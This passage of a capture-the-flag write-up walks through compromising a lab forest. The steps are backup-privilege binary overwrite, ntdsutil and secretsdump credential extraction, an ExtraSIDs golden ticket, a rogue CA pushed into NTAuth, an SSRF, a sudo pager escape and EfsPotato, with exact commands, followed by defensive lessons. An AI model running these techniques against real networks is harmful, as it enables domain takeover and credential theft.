(`[redacted]`), and called `create()` with
`FILE_READ_DATA | FILE_READ_ATTRIBUTES`,
`FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE`,
`FILE_OPEN_FOR_BACKUP_INTENT | FILE_NON_DIRECTORY_FILE`, disposition `FILE_OPEN`.
That read `Users\Administrator\Desktop\flag.txt`:

```text
THM{████…}
```

The 40-byte file is preserved as `evidence/flag5_dccreek_flag.txt`; the request and
observed result are documented in `evidence/flag5_dccreek_backup_read.txt`.

### 5.2 SeRestorePrivilege and the Google Updater task

The same token carries `SeRestorePrivilege`, and `bk_overwrite.py` uses
`FILE_OVERWRITE_IF` together with `FILE_OPEN_FOR_BACKUP_INTENT` to replace a file on
`C$` without taking ownership or changing its ACL. An inventory of services and
scheduled tasks showed a Ready Google Updater task:

```text
\GoogleSystem\GoogleUpdater\GoogleUpdaterTaskSystem143.0.7482.0{[redacted-guid]}
  "C:\Program Files (x86)\Google\GoogleUpdater\143.0.7482.0\updater.exe" --wake --system
```

The services `GoogleUpdaterService143.0.7482.0` and
`GoogleUpdaterInternalService143.0.7482.0` used the same executable as LocalSystem.
Overwriting that binary with `bk_payload.exe` (a Go program) meant that when the
GoogleUpdater task next ran, it executed our code as `S-1-5-18`; there was no need
to start a service ourselves. The payload wrote:

- `C:\Windows\Temp\dc_bk_whoami.txt` — `nt authority\system` (`S-1-5-18`);
- `reg save` copies of `HKLM\SAM`, `HKLM\SECURITY` and `HKLM\SYSTEM`;
- `C:\Windows\Temp\dc_bk_done.txt` — `TIME 2026-12-21T21:43:54Z`.

The hives were pulled back with `bk_get.py` (`dc_bk_sam.hiv`, 61,440 bytes;
`dc_bk_security.hiv`, 32,768 bytes; `dc_bk_system.hiv`, 17,719,296 bytes). On a
domain controller the local SAM holds only local accounts, so the domain hashes
still required the directory database.

### 5.3 `ntdsutil` IFM and `krbtgt`

A second Go payload, `bk_payload2_main.go` → `bk_payload2.exe`, replaced
`updater.exe` again. It ran `ntdsutil.exe` with the arguments
`activate instance ntds`, `ifm`, `create full C:\Windows\Temp\ifm`, `quit`, `quit`,
saved the combined output to `C:\Windows\Temp\ifm_log.txt`, walked the output
directory into `ifm_done.txt`, and wrote a `TIME` marker. The log recorded:

```text
Snapshot {[redacted-guid]} mounted as C:\[redacted]\
     Source Database: C:\[redacted]\Windows\NTDS\ntds.dit
     Target Database: C:\Windows\Temp\ifm\Active Directory\ntds.dit
IFM media created successfully in C:\Windows\Temp\ifm
```

`ifm_done.txt` listed the created files and `TIME 2026-12-21T22:18:05Z` (evidence:
`flag5_dccreek_ifm_log.txt`, `flag5_dccreek_ifm_done.txt`). The important files were
then pulled with `bk_get.py`:

| File | Size (bytes) |
|---|---:|
| `ifm_ntds.dit` | 33,554,432 |
| `ifm_SYSTEM.hiv` | 18,087,936 |
| `ifm_SECURITY.hiv` | 32,768 |

`impacket-secretsdump -ntds ifm_ntds.dit -system ifm_SYSTEM.hiv -security ifm_SECURITY.hiv LOCAL`
extracted the child-domain secrets (verbatim lines in
`flag5_dccreek_secretsdump_excerpt.txt`):

```text
Administrator:500:...:[redacted]:::
DC-CREEK$:1009:...:[redacted]:::
krbtgt:502:...:[redacted]:::
CREEK-FS$:1257:...:[redacted]:::
```

The `krbtgt` NTLM hash `[redacted]` is the signing key for the
next stage.

**Flag 5:**

```text
THM{████…}
```

## Stage 6 — DC-CYPHER: “The Town's Crown”

**Answer:** `THM{████…}`

### 6.1 A child-domain golden ticket with parent ExtraSIDs

The `creek.cypher.local` key was enough to mint a TGT for any principal in that
child domain. `cypher.local` is the parent domain in the same forest, with domain
SID `S-1-5-21-[redacted]`; its Enterprise Admins and Domain
Admins RIDs are `-519` and `-512`. Adding those SIDs as ExtraSIDs to a child-domain
TGT is the classic child → parent path when SID filtering is not enforced on the
intra-forest trust.

```text
impacket-ticketer -nthash [redacted] \
  -domain creek.cypher.local \
  -domain-sid S-1-5-21-[redacted] \
  -extra-sid S-1-5-21-[redacted],S-1-5-21-[redacted] \
  Administrator
```

The resulting `Administrator.ccache` was used with `krb_chain.py`, a small impacket
wrapper that replaces `sendReceive` with a router. It sends KDC traffic for
`CREEK.CYPHER.LOCAL` to the local tunnel on port 1450 and for `CYPHER.LOCAL` to port
1451, which lets the child-domain KDC return the parent-domain referral without a
direct route to either KDC. After requesting `cifs/DC-CYPHER.cypher.local`, the
cross-realm service ticket was written to `st_dccypher.ccache`.

`smb_dc_cat.py` then connected to `127.0.0.1:1452` with that ccache and read the
parent administrator's desktop (transcript excerpt: `flag6_dccypher_read.txt`):

```text
===== \Users\Administrator\Desktop\flag.txt (38)
THM{████…}

===== \Users\Administrator\Desktop\NOTICE.txt (97)
Cypher Creek -- town directory services.
Under Summit Capital Partners interim administration.
```

### 6.2 The parent domain's IFM and the bridge account

With administration on DC-CYPHER available through the same cross-realm session, a
service batch `ifm_cc.bat` was run via SCM over the tunneled SMB connection; it ran
`ntdsutil` IFM and wrote the result under `C:\Windows\Temp\ifmcc`. The files were
pulled with `pull_ifm_cc.py` (`st_both.ccache`, port 1452):

| File | Size (bytes) |
|---|---:|
| `ifmcc_ntds.dit` | 33,554,432 |
| `ifmcc_SYSTEM.hiv` | 17,825,792 |
| `ifmcc_SECURITY.hiv` | 32,768 |

`secretsdump` on this snapshot produced the parent-domain and cross-forest accounts
used in Stage 7:

```text
Administrator:500:...:[redacted]:::
krbtgt:502:...:[redacted]:::
krbtgt:[redacted]:[redacted]
cypher.local\svc-pkibridge:1257:...:[redacted]:::
```

`svc-pkibridge` (RID 1257) is a parent-domain service account whose SID appears in an
access control entry on the SUMMIT forest's PKI configuration objects. That ACE is
the bridge to Stage 7.

**Flag 6:**

```text
THM{████…}
```

## Stage 7 — SUMMIT-DC: “Andy I. Tibet's Office”

**Answer:** `THM{████…}`

### 7.1 From `cypher.local` to SUMMIT-DC

The `cypher.local` domain and the `ransummit.summit` forest are linked by a forest
trust, and DC-CYPHER could reach SUMMIT-DC (`192.168.140.40:445`) even though the
attack box could not. From the DC-CYPHER Administrator session, a small batch ran:

```text
net.exe user svc-pkibridge [redacted] /domain
```

and reported "The command completed successfully." With that password the
`cypher.local\svc-pkibridge` account could bind LDAP to SUMMIT-DC. A directory ACL
query on
`CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransummit,DC=summit`
returned an ACE in the object's SDDL:

```text
(A;CIID;WP;;;S-1-5-21-[redacted])
```

`CIID` is the container-inherited/inherit-only ACE flag combination, `WP` is
`ADS_RIGHT_DS_WRITE_PROP`, and the trustee SID is `svc-pkibridge` (parent domain
`S-1-5-21-[redacted]`, RID `1257`). The same account could also
write `cACertificate` on the existing CA object
`CN=Ransommit-Summit-RootCA,CN=Certification Authorities,...` and on the matching
`CN=... ,CN=AIA,...` object: both counts rose from 2 to 3 during the writes in
section 7.2. In practice, a parent-domain service account could append arbitrary CA
certificates to the three objects that make the SUMMIT forest trust an enterprise CA.

### 7.2 Publishing a rogue CA

The forest already had one CA, `Ransommit-Summit-RootCA`, thumbprint
`[redacted]`. With LDAP writes as `svc-pkibridge`:

1. A 778-byte rogue root `CN=SummitBridgeRoot` (thumbprint
   `[redacted]`) was added to
   `CN=NTAuthCertificates`: count 1 → 2, verified by reading the attribute back
   (`evidence/flag7_ntauth_add.txt`).
2. A second, 813-byte rogue root `CN=SummitBridgeRoot2` (thumbprint
   `[redacted]`, valid 2026-01-01 to 2036-01-01) was
   added to `CN=NTAuthCertificates`, to the
   `CN=Ransommit-Summit-RootCA,CN=Certification Authorities` object, and to
   `CN=Ransommit-Summit-RootCA,CN=AIA`; each attribute count went from 2 to 3 (the
   original CA, the first rogue root, the second rogue root). The AIA and CRL
   distribution URLs pointed at `http://192.168.140.31/crl/` on DC-CYPHER. The raw
   write results are in `evidence/flag7_publish_ca2.txt` (including
   `CRLDIR_OK=True`).

The write appended to the multivalued `cACertificate` attribute rather than replacing
the existing CA. "Rogue CA in NTAuth" is literal: a CA whose private key we held was
now trusted by the forest's NTAuth store.

### 7.3 A forged Administrator certificate

`gen_admin_cert.py` generated an RSA-2048 client certificate and exported it to
`admin500.pfx` (password `[redacted]`). Its relevant fields, read back from
`evidence/flag7_admin500_cert.pem`, are:

```text
Issuer:             CN=SummitBridgeRoot2
Subject:            CN=Administrator
Validity:           2026-01-01 .. 2032-01-01
SAN UPN:            Administrator@ransummit.summit
NTDS CA SID:        S-1-5-21-[redacted]
EKU:                clientAuth, smartcardLogon (1.3.6.1.4.1.311.20.2.2),
                    PKINIT client auth (1.3.6.1.5.2.3.4)
```

### 7.4 PKINIT rejected, LDAPS Schannel accepted

A PKINIT request with `admin500.pfx` returned `KDC_ERROR_CLIENT_NOT_TRUSTED` from
the SUMMIT-DC KDC. A CRL/AIA listener had been prepared at
`http://192.168.140.31/crl/`, but it logged no fetch attempts, so the rejection was
not a CRL retrieval failure. The consistent explanation is the known KDC NTAuth
cache behaviour: the KDC had loaded its NTAuth store before the rogue CA was
published and did not pick up the new CA until a refresh or restart, which was not
performed. That is an inference; the observed result is the PKINIT failure itself.

The LDAP server's Schannel path was immediate. `certipy` v5.1.0 connected to
`ldaps://192.168.140.40:636` with the same PFX and authenticated:

```text
certipy auth -pfx admin500.pfx -password [redacted] \
  -domain ransommit.summit -username Administrator \
  -dc-ip 192.168.140.40 -ldap-shell
```

```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)
[*] Certificate identities:
[*]     SAN UPN: 'Administrator@ransummit.summit'
[*]     Security Extension SID: 'S-1-5-21-[redacted]'
[*] Connecting to 'ldaps://192.168.140.40:636'
[*] Authenticated to '192.168.140.40' as: 'u:RANSOMMIT\Administrator'
Type help for list of commands
```

Inside the LDAP shell, the binder created a new domain user, added it to Domain
Admins, and set a known password:

[redacted]
add_user sq10da
add_group_user "Domain Admins" sq10da
change_password sq10da "[redacted]"
```

The log confirms:

```text
Adding new user with username: sq10da ... result: OK
Adding user: sq10da to group Domain Admins result: OK
Password changed successfully!
```

The initial randomly generated password (printed by certipy as
`[redacted]`) was replaced; the final credential used afterwards was
`RANSOMMIT\sq10da` / `[redacted]`. The full session is in
`evidence/flag7_certipy_ldap4.log`.

### 7.5 Flag 7 and the managing partner's memo

SMB with `sq10da` (`read_flag7.py`) read two files from the SUMMIT-DC Administrator
desktop (`evidence/flag7_read_flag7.log`):

```text
==== \Users\Administrator\Desktop\flag.txt (38)
THM{████…}

==== \Users\Administrator\Desktop\memo-from-the-managing-partner.txt (892)
To the Five --

Patience took the mountain. Five years of good suits and warm handshakes in that
draughty little diner, and they handed us their whole creek one trustee at a time.

The key is ours now, and I made certain it stays ours. I split it the way Adi
taught -- five shares, not copies, and no fewer than three of you can ever put it
whole again. Not four short of a quorum, not two clever ones alone in a room.
Three. That way no single traitor among you can sell it back, and no single hero
can take it back.

And I did not hide the pieces in some child's cipher. They live in the same field
every block of a real cipher lives and dies in -- two hundred and fifty-six of
them, and one irreducible way through. Know the field or the pieces are just noise.
```

The memo is the specification for Stage 8: a 3-of-5 Shamir split over GF(256),
with an invitation to identify the field's irreducible polynomial. "Yield
Everything. Trust Implicitly" gives the four-letter word YETI; "two hundred and
fifty-six" and "one irreducible way" point at GF(256) and its canonical
irreducible polynomial, `0x11b`.

**Flag 7:**

```text
THM{████…}
```

## Stage 8 — The Summit vaults: five shares and “The Vault Door”

**Answer:** `THM{████…}`

By the end of Stage 7 `sq10da` was a Domain Admin in `ransummit.summit` and SUMMIT-DC
could reach the summit hosts; the attack box still could not reach them directly.
The Squid proxy at `192.168.140.250:8080` gave the attack box HTTP access to two
services: the Keystone KMS on `192.168.140.41:8080` and the vault on
`192.168.140.46:8080`. Windows-side workers launched from SUMMIT-DC as `sq10da`
supplied the SSH and SQL access to the remaining hosts.

### 8.1 Keystone KMS: an unauthenticated secret store with a mirror

`GET http://192.168.140.41:8080/` through Squid returned:

```json
{"service":"Keystone KMS","version":"1.5",
 "endpoints":["/kms/v1/secrets","/kms/v1/secrets/<name>",
              "/kms/v1/custody/mirror?target=<url>","/healthz"],
 "custody":"sealed custody keys are not served here; they live on the internal custody node http://127.0.0.1:9900/custody/v1/shard/<id> - use the mirror to reach it"}
```

`/kms/v1/secrets` listed eleven names and their values without authentication. Most
were decoys. The one that mattered was:

```text
signd-maint-credentials: signer.lane:[redacted]
```

The other shard-flavoured names (`shard-vault-02`, `shard-vault-03`,
`wallet-custody-shard`, `backup-shard-cold`) plus `keystone-master-key`,
`legacy-signing-kek`, `tls-web-frontend`, `backup-s3-access`, `db-replica-dsn` and
`grafana-admin-token` were tested and rejected as vault shares. The full list is in
`evidence/flag8_kms_secrets.json`.

### 8.2 Share 1: the mirror SSRF (summit-vault, .41)

The `target` parameter of `/kms/v1/custody/mirror` is fetched by the KMS process
itself, so `127.0.0.1:9900` is reachable from the server even though it is not
exposed externally. Calls were made through Squid:

```text
target=.../shard/shard-vault-01      -> 403 Forbidden
target=.../shard/shard-vault-01/     -> 404 Not Found
target=.../shard/shard-vault-01.json -> 404 Not Found
target=.../shard/SHARD-VAULT-01      -> 200
```

The successful response was:

```json
{"name": "shard-vault-01", "value": "[redacted]"}
```

The case difference is consistent with an authorization gate comparing the raw path
segment case-sensitively while the backend resolves the shard ID case-insensitively;
that explanation is inferred from the four responses. The result is **S1** with
`x = 1`. The transcript-derived excerpt is `evidence/flag8_shard1_kms_ssrf.txt`.

### 8.3 Share 2: summit-sign (.42), a pager escape, and `signd` memory

`signer.lane` (from `signd-maint-credentials`) was the only working password login
found; `ssh` from the SUMMIT-DC worker to `192.168.140.42` succeeded. The login
banner identified the host as the **Office of the CTO**, keyholder “Penguin Zero”.
The host was Ubuntu 24.04.1 LTS.

`sudo -l` showed `signer.lane` was in `%signops`, with:

```text
%signops ALL=(root) NOPASSWD: SETENV: /usr/bin/journalctl -u signd*,
  /usr/bin/journalctl -u signd* -n *, /bin/systemctl restart signd.service,
  /bin/systemctl status signd.service
```

The rule in `/etc/sudoers.d/40-signops` even carried a comment saying `SETENV` is
required so the intended pager escape works on systemd ≥ 255, where the pager runs
in secure mode under sudo unless `SYSTEMD_PAGERSECURE` is overridden.

The shard is not stored in plaintext: `/etc/signd/shard.enc` (33 bytes) is root-only
and is decrypted by `/opt/signd/unseal.py`, run as root from systemd
`ExecStartPre=+`. The script uses an HMAC-SHA256 keystream keyed by
`/etc/signd/wrap.key` and writes the hex shard to `/run/signd/shard`; `signd.py`
loads it into memory and unlinks the file. The plaintext therefore exists only in
the running daemon's memory.

A pager script `/home/signer.lane/pager.sh` was prepared and invoked through the
sudo rule:

```text
sudo SYSTEMD_PAGER=/home/signer.lane/pager.sh SYSTEMD_PAGERSECURE=0 \
  /usr/bin/journalctl -u signd -n 5
```

The command was executed with a PTY (`ssh -tt` from the Windows worker, with
`script -q -e -c "..."` as the fallback) because `journalctl` only starts the pager
when stdout is a terminal. `pager.sh` ran as root and:

- wrote a root proof: `uid=0(root) gid=0(root) groups=0(root)`, with `ptrace_scope`
  = `0`;
- listed `/etc/signd`, `/opt/signd`, `/root` and `/run/signd`;
- copied `unseal.py` and the sudoers rule for the record;
- ran `dump_mem.py`, which found `signd.py` (PID 20278), read `/proc/<pid>/mem`,
  and matched:

```text
SUMMIT_SHARD2:[redacted]
```

Thus **S2** has `x = 2`. The transcript-derived output (including the root proof,
the shard, `unseal.py` and the sudoers rule) is in
`evidence/flag8_shard2_rp55.txt`.

### 8.4 Share 3: summit-sql (.43), EfsPotato, and the Key Escrow backup

A scheduled-task PowerShell worker on summit-sql ran as `RANSOMMIT\sq10da`, a SQL
sysadmin. Through `xp_cmdshell`, commands ran as `RANSOMMIT\svc_sqlsummit`.
`C:\ProgramData\Summit\CUSTODY.txt` named this node as **Records & Archives /
Blizzard Bear**, holder of share 3; `C:\Users\blizzard.bear` existed and was
EFS-protected, so `svc_sqlsummit` could not read it. `msdb.dbo.backupset` showed a
`KeyEscrow` database backup from `2026-11-06T05:07:41` at
`C:\Windows\Temp\keyescrow.bak`; the database was detached and that path no longer
held the file.

`svc_sqlsummit` had `SeImpersonatePrivilege` enabled. PrintSpoofer was blocked by
Defender on this host, so a sanitized EfsPotato source (`efs2.cs`) was compiled with
the target's `csc.exe` into `p.exe` and invoked through `xp_cmdshell`; it returned
`nt authority\system` (sql105). A SYSTEM batch (`sys1.bat`) copied the protected
profile folder to `C:\ProgramData\Summit\bearcopy`; the two files were:

```text
C:\Users\blizzard.bear\Desktop\Blizzard Bear\keyescrow.bak   (2,871,296 bytes)
C:\Users\blizzard.bear\Desktop\Blizzard Bear\README.txt
```

(`evidence/flag8_shard3_efspotato_system.txt`.)

The worker then restored the backup in SQL Server (`sql107.ps1`):

```text
RESTORE DATABASE KeyEscrow
  FROM DISK = N'C:\ProgramData\Summit\bearcopy\Desktop\Blizzard Bear\keyescrow.bak'
  WITH MOVE N'KeyEscrow' TO N'...\DATA\KeyEscrow.mdf',
       MOVE N'KeyEscrow_log' TO N'...\DATA\KeyEscrow_log.ldf', REPLACE;
```

`KeyEscrow` came online and `dbo.CustodyKEK` held:

```text
SummitShardKey | [redacted]
```

(`evidence/flag8_shard3_restore_kek.txt`.) In `sql108.ps1` the same worker opened
the symmetric key with that password and decrypted the shard rows:

```sql
USE ShardDB;
OPEN SYMMETRIC KEY SummitShardKey
  DECRYPTION BY PASSWORD = "[redacted]";
SELECT *, CONVERT(varchar(max), DECRYPTBYKEY(Payload), 2) AS DecryptedPayload
  FROM dbo.KeyShards;
CLOSE SYMMETRIC KEY SummitShardKey;
```

`ShardDB.dbo.KeyShards` had five rows: `1` ledger-test, `2` summit-sql-old,
`3` summit-sql, `4` backup-copy and `5` staging. Row `3` carried the note “Shamir
share 3/5. Sealed by sym key SummitShardKey (pwd=[redacted] KEK) ...” and decrypted to
a UTF-16LE hex string that spells:

```text
[redacted]
```

Rows 1, 2, 4 and 5 were decoys, as were the shard-like KMS secrets. **S3** has
`x = 3`. The complete decrypt output is in `evidence/flag8_shard3_sql108.txt`.

### 8.5 Lagrange over GF(256), and Flag 8

The vault at `http://192.168.140.46:8080` accepts a 3-of-5 quorum. The three known
shares were:

| x | Share | Source |
|---|---|---|
| 1 | `[redacted]` | KMS mirror SSRF |
| 2 | `[redacted]` | `signd` process memory |
| 3 | `[redacted]` | `ShardDB.dbo.KeyShards` row 3 |

The memo's GF(256) hint plus the AES polynomial (`x^8 + x^4 + x^3 + x + 1` = `0x11b`)
gave the field. `vault_unlock_s3.py` treats each byte as a GF(256) element, performs
polynomial arithmetic with the chosen reduction polynomial, and computes the
Lagrange interpolation at `x = 0` byte by byte. It tries the standard irreducible
polynomials; the first candidate, `0x11b`, yielded:

```text
poly=0x11b key=[redacted] -> HTTP 200
{"ok": true, "flag": "THM{████…}"}
```

The request went through Squid (`HTTP POST /unlock`, JSON
`{"key":"[redacted]"}`) at `2026-12-22 14:26:04 UTC`.
`evidence/flag8_vault_unlock.txt` is a transcript-derived excerpt, not a raw HTTP
capture. Only three shares were needed; shares 4 and 5 were never recovered.

**Flag 8:**

```text
THM{████…}
```

## Dead ends and counterevidence

These were tried and did not form part of the final chain:

- **A web-root `cmd.aspx` drop on stream-web.** Requests to `cmd.aspx` in the
  application root and `C:\inetpub\wwwroot` returned 404. The working command channel
  was the in-memory PowerShell reverse agent on TCP 4445, not an `.aspx` file in the
  web root.
- **Finding Flag 2 in the initial broker queues.** The original eight queues held
  provisioning keys, DSNs and S3 credentials, but no flag. `/api/flag`, `/flag`,
  `/api/admin` and `/api/sweep` returned 404, as did guessed queue names (flag,
  midnight, sweep, case variants, a NUL byte and traversal-shaped names). The flag
  only appeared after the room re-armed, in the additional `broker.identity` queue.
- **Creating `RBCDBOT$` over plain LDAP.** A `unicodePwd` write over unencrypted LDAP
  failed (a secure channel is required). The account was created via SAMR over SMB;
  LDAP was used only for the delegation attribute.
- **Direct `certreq`/certipy requests to the SUMMIT CA.** Attempts against the CA
  failed with `SEC_E_WRONG_PRINCIPAL`; web enrollment was disabled. The working route
  was direct LDAP writes to `cACertificate` with the `svc-pkibridge` account.
- **PKINIT with the rogue CA.** Returned `KDC_ERROR_CLIENT_NOT_TRUSTED`; the CRL
  listener saw zero fetches. This was not pursued by rebooting the DC; the LDAPS
  Schannel path worked without it.
- **PrintSpoofer on summit-sql.** Stock `PrintSpoofer64.exe` was blocked by Defender
  as `HackTool:Win32/SpoofPrnt!pz`, and a freshly compiled `sp64.exe` was blocked as
  `HackTool:Win32/SpoofPrnt.A!dha`. Do not retry it on `.43`. A sanitized EfsPotato
  C# variant worked.
- **A recursive search of all of `C:\` from `xp_cmdshell`.** It hung and was
  abandoned; the targeted paths from `backupset` and `CUSTODY.txt` were sufficient.
- **Direct Squid access to `.42`–`.45`.** Requests returned 503 or timed out. Squid
  worked for `.41:8080` (KMS) and `.46:8080` (vault); SSH and SQL to `.42`/`.43` were
  run from the SUMMIT-DC worker instead.
- **Password and GSSAPI SSH to the custody hosts.** Password probes against custodian
  usernames on `.41/.44/.45/.46` failed. GSSAPI SSH failed with "ticket isn't for us"
  for lowercase, FQDN and IP forms; the working login was password SSH as
  `signer.lane` to summit-sign.
- **KMS mirror with lowercase or decorated shard IDs.** `shard-vault-01` returned
  403; a trailing slash and `.json` returned 404; only `SHARD-VAULT-01` returned 200.
- **Shard-like KMS secrets and ShardDB rows.** `shard-vault-02`, `shard-vault-03`,
  `wallet-custody-shard` and `backup-shard-cold` were decoys and did not reconstruct
  the key. ShardDB rows 1, 2, 4 and 5 had similar decoy payloads; only row 3 carried
  the real "Shamir share 3/5" note.
- **The `journalctl` pager without a TTY.** Without a PTY, `journalctl` did not launch
  the pager, so no root code ran; `script -q -e -c` / `ssh -tt` was needed.
  `SYSTEMD_PAGERSECURE=0` was also required with `SETENV` on systemd ≥ 255.
- **Shares 4 and 5.** The 3-of-5 design means the vault opens with three shares; once
  S1, S2 and S3 were recovered, the remaining custody hosts (`summit-registry` `.44`
  and `summit-ops` `.45`) were not needed.
- **Room submission automation as authoritative proof.** Local automation recorded
  `success=False` for the first stream-broker submit (during the reset) and for the
  SUMMIT-DC submit (`2026-12-22T15:27:43`); the stream-web and summit-wallet submits
  have no success line in that local log. The room's own progress indicators and the
  operator's confirmation were used instead. Details are in **Result and validation
  status**.

## Root causes and defensive lessons

1. **Path traversal in `Download.aspx`, with secrets stored in `web.config`.** The
   file name was joined to the application directory without canonicalisation. Both
   the flag and the config were readable. Resolve the path with `realpath()`-style
   canonicalisation, enforce containment inside the allowed directory and use an
   allowlist of downloadable files; never place machine keys, service tokens or
   plaintext flags under a path a download handler can reach.
2. **ViewState deserialization with a static, leaked `machineKey`.** The leaked
   validation key and the Framework20SP1 compatibility switch made the legacy MAC
   forgeable; TypeConfuseDelegate turned it into code execution. Rotate machine keys
   (`machineKey` should be per-app and protected, never pinned in a readable config),
   avoid legacy compatibility modes, use ViewState encryption and MAC, and remove
   unsafe `BinaryFormatter`-compatible gadgets from the app pool. Network egress from
   the web server should also be restricted.
3. **Unauthenticated data-bus API and secrets in retained messages.** `/api/peek` and
   the other broker endpoints had no authentication or authorisation, and
   `gw.provision` carried a private SSH key. The broker had no business exposing
   internal operational messages to the web tier. Require authentication and per-queue
   authorisation, drop or encrypt secrets in message payloads, expire retained
   messages, and segment the broker so that compromise of the web tier cannot read
   provisioning queues. The `broker.identity` startup message also shows that
   "retained" messages can survive and expose secrets after a restart.
4. **A root-run maintenance script writable by the service account.** The systemd
   timer ran `/opt/databus/bin/spool-maint.sh` as root, and `svc-databus` owned and
   could write that directory. Service accounts must not be able to modify any file
   or directory in a root execution path; use root-owned immutable scripts, strict
   permissions, systemd hardening (`ProtectSystem`, `NoNewPrivileges`, `PrivateTmp`),
   and integrity monitoring.
5. **Weak Kerberoastable service password plus `GenericWrite` on a computer object.**
   `svc-bkpexec` had an SPN and a dictionary-crackable password, and could write
   `msDS-AllowedToActOnBehalfOfOtherIdentity` on `CREEK-FS$`. That is a direct path
   to resource-based constrained delegation and Administrator impersonation. Use
   managed service accounts or long random passwords, remove unnecessary write ACEs
   on computer objects, and monitor changes to the RBCD attribute.
6. **A machine account in `BUILTIN\Backup Operators`.** `CREEK-FS$` was the only
   member of a Tier-0 group on the domain controllers. Backup Operators membership
   gave the machine account `SeBackupPrivilege` and `SeRestorePrivilege`, which were
   used to read the DC administrator's desktop and to overwrite a system binary.
   Machine accounts should never be in Backup Operators; backup access belongs to a
   dedicated, logged and MFA-protected backup tier.
7. **Overwriting a privileged updater binary through restore intent.** A writable
   `updater.exe` launched by a `S-1-5-18` scheduled task gave SYSTEM. Protect system
   and updater binaries with OS integrity controls (AppLocker/WDAC, Defender),
   monitor scheduled task and service binary paths, and do not allow backup/restore
   intent writes to executable paths on Tier-0 hosts.
8. **DC IFM snapshot exposing all domain secrets.** `ntdsutil` IFM ran as SYSTEM and
   produced `ntds.dit` plus registry hives, which revealed `krbtgt`. IFM is a normal
   backup operation, but it is also a domain-takeover primitive once an attacker has
   SYSTEM on a DC. Keep DCs in Tier 0, restrict and alert on `ntdsutil`/IFM activity,
   protect backup material, and rotate `krbtgt` after suspected compromise.
9. **Child-domain `krbtgt` plus parent ExtraSIDs.** The `creek.cypher.local` krbtgt
   hash was used to forge a golden ticket carrying parent `cypher.local` EA/DA SIDs,
   compromising the parent DC. Protect every DC in a forest to the same standard,
   enforce SID filtering where compatible, monitor for anomalous TGTs and ExtraSIDs,
   and rotate `krbtgt` twice after a domain compromise.
10. **Cross-forest `WriteProperty` ACE on the PKI trust store.** A parent-domain
    service account had `WP` on `NTAuthCertificates`, the CA container and AIA in the
    `ransummit.summit` forest, and could append rogue CA certificates. Any principal
    with write access to the Public Key Services container or the NTAuth store can
    make arbitrary certificates trusted. Audit and remove cross-forest write ACEs on
    the configuration partition, monitor `cACertificate` changes, and protect the
    NTAuth store as Tier-0 data. The split between PKINIT (KDC cache, rejected the new
    CA) and LDAPS Schannel (accepted it) is a reminder not to rely on one protocol's
    behaviour: both must be protected and tested.
11. **Unauthenticated KMS secret listing and SSRF mirror.** Keystone KMS returned all
    secret values without authentication, and the custody mirror fetched an arbitrary
    `target` URL server-side, exposing the internal `127.0.0.1:9900` shard service.
    Require authentication and authorisation per secret, allowlist mirror targets or
    sign them, do not co-locate decoy and real credentials in the same store, and
    enforce network policy against server-side fetches to loopback/internal services.
12. **`sudo` with `SETENV` on a pager-capable command.** `%signops` could run
    `journalctl -u signd*` as root with `SETENV`; setting `SYSTEMD_PAGER` to an
    attacker-controlled script ran it as root. The sudoers comment says this is the
    intended pager escape; in a real environment, never grant `SETENV` on commands
    that can launch a pager or editor, avoid wildcard command arguments, pin exact
    commands with fixed environment, and apply `SYSTEMD_PAGERSECURE=1` (or equivalent)
    rather than allowing it to be overridden.
13. **EFS backup restored in SQL Server with the KEK on the same server.**
    `svc_sqlsummit` had `SeImpersonatePrivilege`; EfsPotato gave SYSTEM, which could
    read the EFS-protected `Blizzard Bear` profile and restore `keyescrow.bak`. The
    KEK sat in the restored database and decrypted ShardDB in the same instance.
    Disable `xp_cmdshell` where possible, remove `SeImpersonatePrivilege` from SQL
    service accounts, isolate SQL service accounts from EFS keys, and separate the
    key-escrow database/KEK from the shard database and its host.
14. **Custody shares spread across hosts with one shared admin plane.** Shamir 3-of-5
    is cryptographically sound, but three shares were recoverable from hosts that all
    trusted the same `RANSOMMIT` Domain Admin account and shared the same network
    path. Custody should use independent administrative domains, hardware-backed
    secrets/HSMs and dual control; the polynomial `0x11b` is public knowledge and the
    memo's "YETI" hint made the field trivial to guess once the memo was read.

## Result and validation status

| Check | Result |
|---|---|
| Flag 1 | Confirmed: `THM{████…}`. Raw HTTP response in `evidence/flag1_streamweb_http.txt` (first capture `16:25:39 GMT`; raw re-fetch `18:02:16 GMT`), raw live config in `evidence/flag1_webconfig.txt`. The ViewState RCE is a transcript-derived excerpt. |
| Flag 2 | Confirmed: `THM{████…}`. Raw broker JSON in `evidence/flag2_broker_identity.txt`; broker uptime 386 s on the re-armed instance. |
| Flag 3 | Confirmed: `THM{████…}`. Transcript-derived excerpt in `evidence/flag3_creekgw_root.txt`; local submit log records `success=True` at `2026-12-21T18:00:24`. |
| Flag 4 | Confirmed: `THM{████…}`. Raw 33-byte file and 89-byte NOTICE in `evidence/`; local submit log records `success=True` at `2026-12-21T21:27:52+01:00` (green Correct Answer, `4/21`, room progress 50%). |
| Flag 5 | Confirmed: `THM{████…}`. Raw 40-byte flag and IFM artefacts in `evidence/`; local submit log records `success=True` at `2026-12-21T21:45:53+01:00` (green Correct Answer, `5/21`, room progress 62%). |
| Flag 6 | Confirmed: `THM{████…}`. Transcript-derived SMB output in `evidence/flag6_dccypher_read.txt`; local submit log records `success=True` at `2026-12-21T22:23:12+00:00` (green Correct Answer, `6/21`, room progress 75%). |
| Flag 7 | Confirmed: `THM{████…}`. Raw `evidence/flag7_read_flag7.log` and `flag7_certipy_ldap4.log`; the local automation's SUMMIT-DC submit at `2026-12-22T15:27:43` recorded `success=False`. |
| Flag 8 | Confirmed: `THM{████…}`. Transcript-derived vault output in `evidence/flag8_vault_unlock.txt` (source record `97c0e652`, `2026-12-22 14:26:04 UTC`); there is no local submit line for summit-wallet. |
| Named host flags recovered | 8 / 8. The room was closed by the operator after all flags were recovered. |

### Submission and provenance notes

The local room-automation log is preserved as `evidence/room_submits.log`. It is a
local browser-driven record, not a server export. The relevant lines are:

```text
2026-12-21T18:00:24 SUBMIT creek-gw ... success=True
2026-12-21T19:52:23 SUBMIT stream-broker ... success=False
2026-12-21T21:27:52+01:00 SUBMIT creek-fs ... success=True (manual verify: green Correct Answer, 4/21, room progress 50%)
2026-12-21T21:45:53+01:00 SUBMIT DC-CREEK ... success=True (manual verify: green Correct Answer, 5/21, room progress 62%)
